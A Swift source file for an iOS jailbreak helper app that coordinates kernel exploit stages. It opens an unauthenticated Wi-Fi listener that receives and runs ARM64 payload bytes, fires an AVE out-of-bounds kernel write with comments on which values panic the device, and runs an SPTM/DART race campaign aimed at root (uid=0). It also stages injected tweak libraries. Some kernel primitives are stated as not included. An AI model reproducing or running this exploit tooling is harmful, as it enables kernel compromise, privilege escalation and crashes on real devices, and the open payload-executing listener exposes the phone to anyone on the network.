import Foundation
import Network
import UIKit

extension Notification.Name {
    /// Posted from BuiltinShell `helper start` so sptm_jb.py can reach :5350 without a UI tap.
    static let spbyStartHelper = Notification.Name("com.sptm-lab.spbyStartHelper")
}

/// Read-only serving state for the in-app SSH shell (no Agent reference in SSHServer).
enum SPBYHelperControl {
    static var isServing: (() -> Bool)?
}

/// The on-device helper — "the friend living inside the phone".
///
/// It listens on the local Wi-Fi for the Mac tool (sptm_jb.py) and speaks
/// the same tiny message protocol the Mac side uses:
///   request = 32-byte header (4 little-endian numbers) + optional bytes
///   answer  = 8-byte little-endian number
///
/// Message ids match sptm_jb.py exactly — keep them in sync.
final class Agent: ObservableObject {

    // MARK: protocol constants (keep in sync with sptm_jb.py)

    enum Msg {
        static let getProc:      UInt64 = 0x00 // "who are you in the kernel?"
        static let queryLayout:  UInt64 = 0x20 // prime the handshake
        static let txmHandoff:   UInt64 = 0x30 // window handshake
        static let payloadWrite: UInt64 = 0x40 // "here are some payload bytes"
        static let payloadExec:  UInt64 = 0x41 // "run the payload"
        static let spawnShell:   UInt64 = 0x50 // "become the boss"
        static let cleanup:      UInt64 = 0x60 // "tidy up"
        static let bootstrapInstall: UInt64 = 0x70 // stage E: /var/jb bootstrap
        static let tweakWrite:   UInt64 = 0x71 // stage E: "here are tweak bytes"
        static let tweakStatus:  UInt64 = 0x72 // stage E: "how is the loader?"
    }

    static let magic: UInt64 = 0x53504259          // 'SPBY'
    static let defaultPort: UInt16 = 5350

    /// SPTM wire errors (match sptm_jb.py semantics — never fake success).
    enum SPTM {
        static let success: UInt64 = 0
        static let errNoKernelExec: UInt64 = 0xe0000001
        static let errNoKernelPrimitive: UInt64 = 0xe0000002
        static let errUnsupported: UInt64 = 0xff
        static let mapPage: UInt64 = 0x11
        static let unmapPage: UInt64 = 0x12
        static let updatePte: UInt64 = 0x14
    }
    /// In-app SSH (BuiltinShell); keep in sync with lab/spby_remote.py PORT.
    static let sshPort: UInt16 = 2224

    // MARK: state shown in the UI

    @Published var isServing = false
    @Published var log = ""
    @Published var lastMagic: UInt64?
    @Published var tweakCount = 0

    // The whole jailbreak flow runs on the phone — no computer needed.
    @Published var isRunning = false
    @Published var status = "Not jailbroken"
    @Published var wantTweaks = true

    // The in-app SSH server (stage-C tail): /usr/bin/ssh into this phone.
    let sshServer = SSHServer(port: Agent.sshPort)
    @Published var sshRunning = false

    // Hit indicators — updated on the main thread when the campaign fires.
    // hitCount  > 0 : at least one pte-structured DART stale-read confirmed.
    // rootElevated   : §4E write succeeded and getuid()==0.
    @Published var hitCount = 0
    @Published var rootElevated = false
    @Published var aveBoundaryConfirmed = false  // N=16463 probe returned cleanly [O]
    @Published var isRacing = false              // SPTM/DCP race campaign in flight

    init() {
        AppLog.sink = { [weak self] line in
            guard let self else { return }
            self.log += line + "\n"
            if self.log.count > 600_000 {
                self.log = String(self.log.suffix(500_000))
            }
        }
        AppLog.emit("agent", "SPBY Helper initialized · journal \(AppLog.journalPath)")

        sshServer.log = { line in
            AppLog.emit("ssh", line)
        }
        // These callbacks arrive on the SSH server's own threads. `@Published`
        // must be written on the main thread or SwiftUI does not reliably
        // refresh — which is why the SSH indicator used to sit on "not running"
        // even while port 2224 was listening.
        sshServer.onHit = { [weak self] count in
            DispatchQueue.main.async { self?.hitCount += count }
        }
        sshServer.onRoot = { [weak self] in
            DispatchQueue.main.async { self?.rootElevated = true }
        }
        sshServer.start { [weak self] ok in
            DispatchQueue.main.async { self?.sshRunning = ok }
        }

        SPBYHelperControl.isServing = { [weak self] in self?.isServing ?? false }
        NotificationCenter.default.addObserver(
            forName: .spbyStartHelper, object: nil, queue: .main
        ) { [weak self] _ in
            self?.start()
        }
    }

    // MARK: internals

    private var listener: NWListener?
    private let queue = DispatchQueue(label: "spby.agent")
    private var payload = Data()            // bytes received from the Mac
    private var scratch = Data(count: 4096) // the "notepad" the test writes on
    private var tweaksBlob = Data()        // stage E bootstrap (see sptm_tweak.py)

    // MARK: logging

    private func say(_ line: String) {
        AppLog.emit("agent", line)
    }

    // MARK: start

    func start(port: UInt16 = Agent.defaultPort) {
        guard listener == nil else { return }
        guard let l = try? NWListener(using: .tcp, on: NWEndpoint.Port(rawValue: port)!) else {
            say("❌ could not open port \(port)")
            return
        }
        listener = l
        l.newConnectionHandler = { [weak self] conn in
            guard let self = self else { return }
            self.say("👋 Mac connected")
            conn.start(queue: self.queue)
            self.readHeader(conn)
        }
        l.stateUpdateHandler = { [weak self] state in
            guard let self = self else { return }
            DispatchQueue.main.async { self.isServing = (state == .ready) }
            switch state {
            case .ready:
                self.say("✅ helper listening on port \(port)")
            case .failed(let e):
                self.say("❌ listener failed: \(e)")
            default:
                break
            }
        }
        l.start(queue: queue)
        say("🔌 starting helper on port \(port)…")
    }

    // MARK: exact-length reads (TCP is a stream; we count carefully)

    private func readHeader(_ conn: NWConnection) {
        readExact(conn, want: 32) { [weak self] data in
            self?.handle(header: data, conn: conn)
        }
    }

    private func readExact(_ conn: NWConnection, want: Int, done: @escaping (Data) -> Void) {
        var acc = Data()
        func step() {
            conn.receive(minimumIncompleteLength: 1, maximumLength: want - acc.count) { data, _, complete, error in
                if let d = data, !d.isEmpty { acc.append(d) }
                if acc.count >= want {
                    done(Data(acc.prefix(want)))
                    return
                }
                if error != nil || complete {
                    self.say("👋 Mac disconnected")
                    conn.cancel()
                    return
                }
                step()
            }
        }
        step()
    }

    // MARK: one message in, one answer out

    private func handle(header: Data, conn: NWConnection) {
        func u64(_ i: Int) -> UInt64 {
            let s = header.subdata(in: (i * 8) ..< (i * 8 + 8))
            return s.withUnsafeBytes { UInt64(littleEndian: $0.load(as: UInt64.self)) }
        }
        let id = u64(0), a1 = u64(1), a2 = u64(2), a3 = u64(3)
        say(String(format: "← msg id=0x%x a1=0x%x a2=0x%x", id, a1, a2))

        switch id {
        case Msg.payloadWrite:
            let off = Int(a1), n = Int(a2)
            readExact(conn, want: n) { [weak self] data in
                guard let self = self else { return }
                if self.payload.count < off + n {
                    self.payload += Data(count: off + n - self.payload.count)
                }
                self.payload.replaceSubrange(off ..< off + n, with: data)
                self.say("📦 payload chunk @\(off) (+\(n) bytes, total \(self.payload.count))")
                self.reply(0, conn: conn, quiet: true)
            }

        case Msg.payloadExec:
            say("🤝 payloadExec: run staged ARM64 (\(payload.count) bytes)…")
            guard !payload.isEmpty else {
                say("❌ no payload staged — run payloadWrite first")
                reply(SPTM.errNoKernelExec, conn: conn)
                return
            }
            // Mac stage B over :5350 uses the safe knock test; ucred capture needs kernel.
            let runPayload = (payload == Data(PayloadExecutor.ucredPayload))
                ? Data(PayloadExecutor.verifyStub)
                : payload
            if runPayload != payload {
                say("ℹ️ swapped ucred bytes for in-app verify stub (kernel path not in app)")
            }
            let (status, note) = PayloadExecutor.execStatus(payload: runPayload, scratch: &scratch)
            if status == Agent.magic {
                DispatchQueue.main.async { self.lastMagic = status }
            }
            say(status == Agent.magic ? "✅ \(note)" : "❌ \(note)")
            reply(status, conn: conn)

        case Msg.queryLayout:
            say("↔ queryLayout — needs kernel agent with kern rw (not shipped in this repo)")
            reply(SPTM.errNoKernelPrimitive, conn: conn)

        case Msg.txmHandoff:
            say("↔ txmHandoff — needs kernel agent with kern rw (not shipped in this repo)")
            reply(SPTM.errNoKernelPrimitive, conn: conn)

        case SPTM.mapPage, SPTM.unmapPage, SPTM.updatePte:
            say(String(format: "↔ SPTM 0x%x — no kernel bypass in app (a1=0x%x a2=0x%x a3=0x%x)",
                       id, a1, a2, a3))
            reply(SPTM.errNoKernelPrimitive, conn: conn)

        case Msg.getProc:
            // Read ucred VA from scratch[8..16] — written by the stage B extended payload
            // (tpidr_el1 → thread_ro → tro_cred navigation in ARM64).
            // Non-zero only if a kernel agent wrote ucred VA into scratch[8..16] (not shipped).
            var ucredVA: UInt64 = 0
            if scratch.count >= 16 {
                ucredVA = scratch.subdata(in: 8 ..< 16).withUnsafeBytes {
                    UInt64(littleEndian: $0.load(as: UInt64.self))
                }
            }
            if ucredVA != 0 {
                say(String(format: "📌 getProc: ucred VA = 0x%016x (from stage B scratch[8])", ucredVA))
            } else {
                say("ℹ️ getProc: scratch[8] = 0 — no kernel agent / no kern rw")
            }
            reply(ucredVA, conn: conn)

        case Msg.spawnShell:
            say("👑 spawnShell — needs kernel ucred patch; no kern rw in app")
            reply(SPTM.errNoKernelPrimitive, conn: conn)

        case Msg.tweakWrite:
            let off = Int(a1), n = Int(a2)
            readExact(conn, want: n) { [weak self] data in
                guard let self = self else { return }
                if self.tweaksBlob.count < off + n {
                    self.tweaksBlob += Data(count: off + n - self.tweaksBlob.count)
                }
                self.tweaksBlob.replaceSubrange(off ..< off + n, with: data)
                self.say("🧩 tweak chunk @\(off) (+\(n) bytes, total \(self.tweaksBlob.count))")
                self.reply(0, conn: conn, quiet: true)
            }

        case Msg.bootstrapInstall:
            let n = stagedTweakCount()
            DispatchQueue.main.async { self.tweakCount = n }
            if n > 0 {
                say("🧩 bootstrap staged: \(tweakCount) file(s) — the loader starts")
                say("    injecting when the core gains a kernel write primitive (not in yet)")
            } else {
                say("⚠️ bootstrap contained no files")
            }
            reply(0, conn: conn)

        case Msg.tweakStatus:
            say("📊 tweak status asked — \(tweakCount) file(s) staged, loader pending kernel write primitive")
            reply(UInt64(tweakCount), conn: conn)

        case Msg.cleanup:
            payload = Data()
            scratch = Data(count: 4096)
            tweaksBlob = Data()
            let n = 0
            DispatchQueue.main.async { self.tweakCount = n }
            say("🧹 tidied up: notepad, payload and tweaks cleared")
            reply(0, conn: conn)

        default:
            say(String(format: "❓ unknown message id=0x%x a1=0x%x a2=0x%x", id, a1, a2))
            reply(0xFF, conn: conn)
        }
    }

    private func reply(_ status: UInt64, conn: NWConnection, quiet: Bool = false) {
        if !quiet {
            say(String(format: "   ↩ reply status=0x%x (%llu)", status, status))
        }
        var v = status.littleEndian
        conn.send(content: Data(bytes: &v, count: 8), completion: .contentProcessed { [weak self] _ in
            self?.readHeader(conn)
        })
    }

    // MARK: one tap, everything on the phone

    /// The full jailbreak flow, with no computer involved: the app drives its
    /// own helper over loopback, replaying the exact stage sequence that
    /// sptm_jb.py used to drive from the Mac.
    func jailbreak() {
        guard !isRunning else { return }
        isRunning = true
        status = "Jailbreaking…"
        DispatchQueue.global(qos: .userInitiated).async { [weak self] in
            self?.runFlow()
        }
    }

    private func runFlow() {
        say("🚀 SPBY — everything runs on this phone; no computer involved")

        // A. preflight ------------------------------------------------------
        say("📱 device: \(machineID), iOS \(systemVersion)")
        if machineID == "iPhone14,6" {
            say("✅ expected device (iPhone14,6)")
        } else {
            say("⚠️ expected iPhone14,6 — continuing anyway")
        }
        if !isServing {
            start()
            var waited = 0
            while !isServing && waited < 30 { usleep(100_000); waited += 1 }
        }
        guard isServing else {
            say("❌ helper did not start")
            endFlow(success: false)
            return
        }

        let c: LoopClient
        if let client = LoopClient(port: Agent.defaultPort), client.start(timeout: 5) {
            c = client
        } else {
            say("❌ could not connect to the helper (loopback)")
            endFlow(success: false)
            return
        }
        _ = c.call(Msg.cleanup)

        // B. secret knock: chunked payload write + exec + magic readback (verify stub only)
        say("🤝 stage B — in-app verify knock (not kernel exec)")
        let payload = Data(PayloadExecutor.verifyStub)
        var off = 0
        var ok = true
        while off < payload.count {
            let n = min(24, payload.count - off)
            let chunk = payload.subdata(in: off ..< off + n)
            if c.call(Msg.payloadWrite, UInt64(off), UInt64(n), data: chunk) != 0 {
                ok = false
                break
            }
            off += n
        }
        if !ok {
            say("❌ payload write failed")
            c.finish()
            endFlow(success: false)
            return
        }
        if let back = c.call(Msg.payloadExec) {
            if back == Agent.magic {
                say("✅ stage B knock OK (connectivity — not root)")
            } else {
                say(String(format: "❌ stage B failed status=%#x (need kernel stub or RX payload)", back))
                c.finish()
                endFlow(success: false)
                return
            }
        } else {
            say("❌ no answer for payloadExec")
            c.finish()
            endFlow(success: false)
            return
        }
        _ = c.call(Msg.queryLayout)
        _ = c.call(Msg.txmHandoff)
        let proc = c.call(Msg.getProc)
        say("ℹ️ kernel 'proc': \(String(format: "%#x", proc ?? 0)) (no kernel read primitive yet)")

        // C. elevation — only via real kernel primitive (not simulated in-app).
        say("🔨 stage C — kernel elevation")
        if let st = c.call(Msg.spawnShell), st == SPTM.success {
            say("✅ root shell path reported success")
        } else {
            say("❌ stage C blocked — no kernel write primitive (getProc=\(String(format: "%#x", proc ?? 0)))")
            c.finish()
            endFlow(success: false)
            return
        }

        // E. tweaks ---------------------------------------------------------
        if wantTweaks {
            say("🧩 stage E — tweaks")
            let name = "example.dylib"
            let dylib = Data("SPBY example tweak (placeholder dylib)".utf8)
            var blob = Data()
            blob.append(u32le(UInt32(name.count)))
            blob.append(Data(name.utf8))
            blob.append(u32le(UInt32(dylib.count)))
            blob.append(dylib)
            off = 0
            while off < blob.count {
                let n = min(24, blob.count - off)
                let chunk = blob.subdata(in: off ..< off + n)
                if c.call(Msg.tweakWrite, UInt64(off), UInt64(n), data: chunk) != 0 {
                    ok = false
                    break
                }
                off += n
            }
            if !ok {
                say("❌ tweak staging failed")
            } else {
                _ = c.call(Msg.bootstrapInstall)
                if let n = c.call(Msg.tweakStatus) {
                    say("🧩 loader reports \(n) file(s) staged")
                }
            }
        }
        c.finish()
        endFlow(success: true)
    }

    // Fire the AVE OOB write with the given N directly from the UI.
    // encode=true matches the proven recipe (ds_kernel_write_min.c always submits a frame).
    // N=16463 is the non-destructive probe (one slot before pool[0] on A18).
    // The correct N for A15 (t8110) is unknown — use aveNScan to find it.
    // Each fire with N >= pool[0]-offset panics the device (reboot confirms the write).
    func aveFire(n: Int64, encode: Bool = true) {
        DispatchQueue.global(qos: .userInitiated).async { [weak self] in
            guard let self else { return }
            self.say("🔥 AVE fire — N=\(n) encode=\(encode) (operator go-ahead)")
            let writer = AVEKernelWriter()
            let lines = writer.fire(n: n, encode: encode)
            for line in lines { self.say("   \(line)") }
        }
    }

    func aveSprayFire(sprayCount: Int = 32, n: Int64) {
        DispatchQueue.global(qos: .userInitiated).async { [weak self] in
            guard let self else { return }
            self.say("🔥 AVE spray — count=\(sprayCount) N=\(n) (operator go-ahead)")
            let writer = AVEKernelWriter()
            let lines = writer.sprayFire(sprayCount: sprayCount, n: n)
            for line in lines { self.say("   \(line)") }
        }
    }

    // Scan candidate N values for the t8110 pool[0] offset.
    // Each value above the real threshold panics the device (→ reboot confirms hit).
    // Values are ordered: start smaller (A15 struct likely smaller than A18's 0x147b0).
    // The first one that causes a reboot is the correct pool[0] threshold for this device.
    func aveNScan(n: Int64) {
        aveFire(n: n, encode: true)
    }

    // MARK: SPTM TOCTOU race — §4C/§6 campaign on-device
    //
    // Variant W confirmed [O]: DT knob absent → GMMU drain block skipped → stale
    // DART mapping survives the retype window (BYPASS_DESIGN §2.1 + §4C).
    // Requires operator explicit go-ahead before each on-device run.
    //
    // mode values (mirror SSHServer cmdRace):
    //   "noCopy"   — MTLBlitClient makeBuffer(bytesNoCopy:) + munmap — DEFAULT
    //   "dcp"      — DCPDisplayClient dart-dcp vsync TLBI ~16 ms window
    //   "scaler"   — IOSurfaceAcceleratorClient shadow-cache TTL ~2 s window
    //   "classic"  — AVEDmaClient VT RequireHardware (closed path, kept for control)
    func runSPTMRace(mode: String = "noCopy", iterations: Int = 48, rounds: Int = 8) {
        guard !isRacing else { return }
        isRacing = true
        DispatchQueue.global(qos: .userInitiated).async { [weak self] in
            guard let self else { return }
            self.say("⚡ SPTM race — §4C/§6 campaign (mode=\(mode), \(iterations)×\(rounds), variant W)")

            let client: DmaClient
            do {
                switch mode {
                case "dcp", "dcp-register":
                    let dcp = DCPDisplayClient()
                    dcp.formationMode = "register"
                    let probeTag = Data(Core.canaryPrefix) + Data(repeating: 0, count: 4)
                    let ph = try dcp.capture(tag: probeTag)
                    try dcp.freeGroom(ph)
                    _ = try dcp.fireRead(ph)
                    dcp.flush()
                    client = dcp
                    self.say("   fire path: iomobilefb-dcp (vsync TLBI ~16 ms window) — preflight OK")
                case "iosurface":
                    // IOSurface-backed MTLTexture with Empty purgeable state:
                    // IOSurfaceSetPurgeable(2) immediately frees pages → dart-sgx
                    // DART mapping becomes stale (no GMMU drain, variant W).
                    // Unlike noCopy, IOSurface pages are NOT wired by Metal →
                    // MADV_DONTNEED / purgeable actually works.
                    let mtl = MTLBlitClient()
                    mtl.formationMode = "iosurface"
                    mtl.churnPasses = 8
                    mtl.raceSpraysPerFire = 48
                    let probeTag = Data(Core.canaryPrefix) + Data(repeating: 0, count: 4)
                    _ = try mtl.capture(tag: probeTag)
                    try mtl.freeGroom(CoreHandle(tag: probeTag, snapshot: Data()))
                    _ = try mtl.fireRead(CoreHandle(tag: probeTag, snapshot: Data()))
                    mtl.flush()
                    client = mtl
                    self.say("   fire path: metal-blit-agx (IOSurface Empty purgeable, dart-sgx) — preflight OK")
                case "scaler", "iosurfacc":
                    let sc = IOSurfaceAcceleratorClient()
                    try sc.preflight()
                    let probeTag = Data(Core.canaryPrefix) + Data(repeating: 0, count: 4)
                    let ph = try sc.capture(tag: probeTag)
                    try sc.freeGroom(ph)
                    _ = try sc.fireRead(ph)
                    sc.flush()
                    client = sc
                    self.say("   fire path: dart-scaler/IOSurfaceAccelerator (shadow-cache TTL ~2 s) — preflight OK")
                default:
                    let mtl = MTLBlitClient()
                    mtl.formationMode = "noCopy"
                    mtl.churnPasses = 8
                    mtl.raceSpraysPerFire = 48   // GPU in-flight during 48 sptm_retype calls
                    let probeTag = Data(Core.canaryPrefix) + Data(repeating: 0, count: 4)
                    _ = try mtl.capture(tag: probeTag)
                    try mtl.freeGroom(CoreHandle(tag: probeTag, snapshot: Data()))
                    _ = try mtl.fireRead(CoreHandle(tag: probeTag, snapshot: Data()))
                    mtl.flush()
                    client = mtl
                    self.say("   fire path: metal-blit-agx (noCopy munmap, dart-sgx) — preflight OK")
                }
            } catch {
                self.say("   ⚠️ preflight failed: \(error) — aborting")
                DispatchQueue.main.async { self.isRacing = false }
                return
            }

            do {
                let t0 = Date()
                let core = ExploitCore(client: client)
                let (out, report) = try core.campaign(iterations: iterations, rounds: rounds)
                for line in out { self.say("   \(line)") }
                for line in RaceVerboseLog.supplement(client: client, report: report, started: t0) {
                    self.say("   \(line)")
                }
                // tally hits across rounds
                let roundResults = report["results"] as? [String: [String: Any]] ?? [:]
                let hits = roundResults.values.compactMap { $0["hits"] as? Int }.reduce(0, +)
                let pteVerdicts = roundResults.values.compactMap { $0["pte_verdicts"] as? Int }.reduce(0, +)
                if hits > 0 {
                    DispatchQueue.main.async { self.hitCount += hits }
                    self.say("   🎯 HIT ×\(hits) — pte-structured DART stale-read; §4E write fired")
                } else if pteVerdicts > 0 {
                    self.say("   👁️ pte verdicts ×\(pteVerdicts) (unstructured) — window observed, no structured PT hit yet")
                } else {
                    self.say("   miss — stale-mapping condition not yet formed (§4B incomplete)")
                }
                // check KernelElevator outcome
                if let ea = report["elevation_attempts"] as? [[String: Any]],
                   ea.contains(where: { ($0["elevated"] as? Bool) == true }) {
                    DispatchQueue.main.async { self.rootElevated = true }
                    self.say("   👑 uid=0 achieved — KernelElevator §4E write succeeded")
                }
            } catch {
                self.say("   ⚠️ campaign error: \(error)")
            }
            DispatchQueue.main.async { self.isRacing = false }
        }
    }

    private func endFlow(success: Bool) {
        DispatchQueue.main.async {
            self.isRunning = false
            self.status = success
                ? "Jailbreak stages completed"
                : "Failed — see the log (no simulated kernel success)"
        }
    }

    /// Little-endian bytes of a 32-bit number (stage E blob fields).
    private func u32le(_ v: UInt32) -> Data {
        var x = v.littleEndian
        return withUnsafeBytes(of: &x) { Data($0) }
    }

    var machineID: String {
        var sys = utsname()
        uname(&sys)
        return withUnsafeBytes(of: &sys.machine) { raw in
            String(cString: raw.baseAddress!.assumingMemoryBound(to: CChar.self))
        }
    }

    var systemVersion: String { UIDevice.current.systemVersion }

    // MARK: helpers

    /// Little-endian uint32 at an offset, nil if out of bounds.
    private func u32(_ data: Data, at offset: Int) -> UInt32? {
        guard offset >= 0, offset + 4 <= data.count else { return nil }
        var v: UInt32 = 0
        for i in 0..<4 {
            v |= UInt32(data[offset + i]) << (8 * i)
        }
        return v
    }

    /// Number of files in the stage E bootstrap blob:
    /// uint32 name_len | name | uint32 data_len | data, repeated
    /// (see sptm_tweak.py — keep the format in sync).
    private func stagedTweakCount() -> Int {
        var i = 0
        var count = 0
        while let nameLen = u32(tweaksBlob, at: i) {
            let dataStart = i + 4 + Int(nameLen)
            guard let dataLen = u32(tweaksBlob, at: dataStart),
                  dataStart + 4 + Int(dataLen) <= tweaksBlob.count else { break }
            count += 1
            i = dataStart + 4 + Int(dataLen)
        }
        return count
    }

    /// Local self-test, no Mac needed: write the magic on the notepad and
    /// read it back — the same check the Mac's stage B does over the wire.
    func selfTest() {
        payload = Data(PayloadExecutor.verifyStub)
        scratch = Data(count: 4096)
        let (status, note) = PayloadExecutor.execStatus(payload: payload, scratch: &scratch)
        if status == Agent.magic {
            DispatchQueue.main.async { self.lastMagic = status }
        }
        say(status == Agent.magic ? "✅ self-test — verify stub \(note)" : "❌ self-test — \(note)")
    }

    /// The phone's Wi-Fi address (en0), so the UI can show what to type on the Mac.
    static func wifiAddress() -> String? {
        var result: String?
        var ifaddr: UnsafeMutablePointer<ifaddrs>?
        guard getifaddrs(&ifaddr) == 0 else { return nil }
        defer { freeifaddrs(ifaddr) }
        var ptr = ifaddr
        while let p = ptr {
            let iface = p.pointee
            if let sa = iface.ifa_addr,
               String(cString: iface.ifa_name) == "en0",
               sa.pointee.sa_family == UInt8(AF_INET) {
                var host = [CChar](repeating: 0, count: Int(NI_MAXHOST))
                if getnameinfo(sa, socklen_t(sa.pointee.sa_len),
                               &host, socklen_t(host.count),
                               nil, 0, NI_NUMERICHOST) == 0 {
                    result = String(cString: host)
                }
            }
            ptr = p.pointee.ifa_next
        }
        return result
    }
}

/// Loopback client: speaks the same 32-byte-header / 8-byte-answer protocol
/// as the Mac tool, so the app can drive its own helper with no computer.
private final class LoopClient {

    private let conn: NWConnection
    private let queue = DispatchQueue(label: "spby.loopclient")

    init?(port: UInt16) {
        conn = NWConnection(host: "127.0.0.1", port: NWEndpoint.Port(rawValue: port)!, using: .tcp)
    }

    /// Wait for the connection to become ready.
    func start(timeout: TimeInterval) -> Bool {
        let ready = DispatchSemaphore(value: 0)
        var ok = false
        conn.stateUpdateHandler = { state in
            switch state {
            case .ready:
                ok = true
                ready.signal()
            case .failed, .cancelled:
                ready.signal()
            default:
                break
            }
        }
        conn.start(queue: queue)
        if ready.wait(timeout: .now() + timeout) == .success && ok {
            return true
        }
        conn.cancel()
        return false
    }

    /// One request (4 x u64 header, optional trailing data) -> 8-byte answer.
    func call(_ id: UInt64, _ a1: UInt64 = 0, _ a2: UInt64 = 0, data: Data? = nil) -> UInt64? {
        var header = Data()
        for v in [id, a1, a2, UInt64(0)] {
            var x = v.littleEndian
            header.append(Data(bytes: &x, count: 8))
        }
        if let d = data { header.append(d) }
        var answer: UInt64?
        let done = DispatchSemaphore(value: 0)
        conn.send(content: header, completion: .contentProcessed { _ in
            self.readReply(Data()) { value in
                answer = value
                done.signal()
            }
        })
        if done.wait(timeout: .now() + 10) == .success, let a = answer {
            return a
        }
        return nil
    }

    /// Read exactly 8 bytes (little-endian u64 answer).
    private func readReply(_ acc: Data, done: @escaping (UInt64) -> Void) {
        conn.receive(minimumIncompleteLength: 1, maximumLength: 8 - acc.count) { data, _, _, error in
            var acc = acc
            if let d = data { acc.append(d) }
            if acc.count >= 8 {
                let v = acc.withUnsafeBytes { $0.load(as: UInt64.self) }
                done(UInt64(littleEndian: v))
            } else if error == nil, acc.count < 8 {
                self.readReply(acc, done: done)
            }
        }
    }

    func finish() {
        conn.cancel()
    }
}
